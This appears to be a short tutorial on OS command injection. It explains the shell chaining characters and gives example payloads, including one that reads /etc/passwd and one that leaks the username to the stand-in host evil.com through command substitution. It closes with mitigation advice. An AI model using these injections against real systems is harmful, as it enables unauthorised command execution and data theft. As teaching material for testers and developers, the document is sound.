# The Injection Characters (Metacharacters)

To successfully inject a command, you need to break out of the intended command and start a new one. Operating system shells (like Bash or PowerShell) use special characters to link commands together.

**1. The Semicolon (`;`) - Linux Only:**
Executes the first command, and then *always* executes the second command, regardless of whether the first one succeeded or failed.
`ping 127.0.0.1; ls -la`

**2. The Logical AND (`&&`) - Linux & Windows:**
Executes the second command *only if* the first command succeeds without errors.
`ping 127.0.0.1 && cat /etc/passwd`

**3. The Logical OR (`||`) - Linux & Windows:**
Executes the second command *only if* the first command FAILS. This is highly useful if the developer's command is broken or you input invalid data to force a failure.
`ping invalid_ip || whoami`

**4. The Pipe (`|`) - Linux & Windows:**
Takes the output of the first command and feeds it directly into the second command. Even if the output isn't compatible, it still forces the second command to run.
`ping 127.0.0.1 | id`

**5. Command Substitution (`` ` `` or `$()`) - Linux Only:**
This tells the shell to execute the command inside the backticks/parentheses *first*, and then use the output of that command as text for the main command.
`ping -c 4 $(whoami).evil.com` (If the user is 'root', it pings `root.evil.com`).

**Where to Look (Golden Points):**
*   **Fuzzing is Key:** When testing an input field, you must test *all* of these characters. A developer might have specifically filtered out the semicolon (`;`) but completely forgot to filter out the pipe (`|`) or the backticks (`` ` ``).

<br>

# Prevention / Mitigation
*   **Avoid Calling OS Commands:** The best defense is to never use functions like `system()`, `exec()`, or `os.popen()`. Use built-in language libraries instead (e.g., use a native Python library to ping an IP rather than calling the terminal's `ping` command).
*   **Strict Input Validation:** If you must pass user input to a command, validate it against a rigid whitelist of acceptable characters (e.g., strictly alphanumeric).
*   **Use Safe Execution APIs:** If calling a command is unavoidable, use secure APIs that do not invoke a shell. Pass the command and its arguments as an array of strings (e.g., `subprocess.run(['ping', '-c', '4', user_ip])`) so hackers cannot inject shell metacharacters like `;` or `|`.
